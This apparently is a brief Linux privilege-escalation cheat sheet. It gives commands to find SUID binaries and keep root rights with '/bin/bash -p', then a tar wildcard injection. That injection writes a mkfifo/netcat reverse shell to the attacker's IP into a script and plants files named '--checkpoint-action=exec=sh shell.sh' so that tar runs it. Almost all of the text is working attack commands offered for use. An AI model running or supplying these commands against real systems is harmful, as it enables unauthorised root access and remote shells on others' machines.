# Exploiting SUID Executables(bash, binary)
### Search for SUID files and exploit
* Search `find / -perm /4000 2>/dev/null` or  `find / -perm -u=s -type f 2>/dev/null`
* Exploit `ls -l /bin/bash` `/bin/bash -p`

# Exploit tar wildcards
https://www.helpnetsecurity.com/2014/06/27/exploiting-wildcards-on-linux/
```
echo "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc <your ip>
1234 >/tmp/f" > shell.sh
touch "/var/www/html/--checkpoint-action=exec=sh shell.sh"
touch "/var/www/html/--checkpoint=1"
```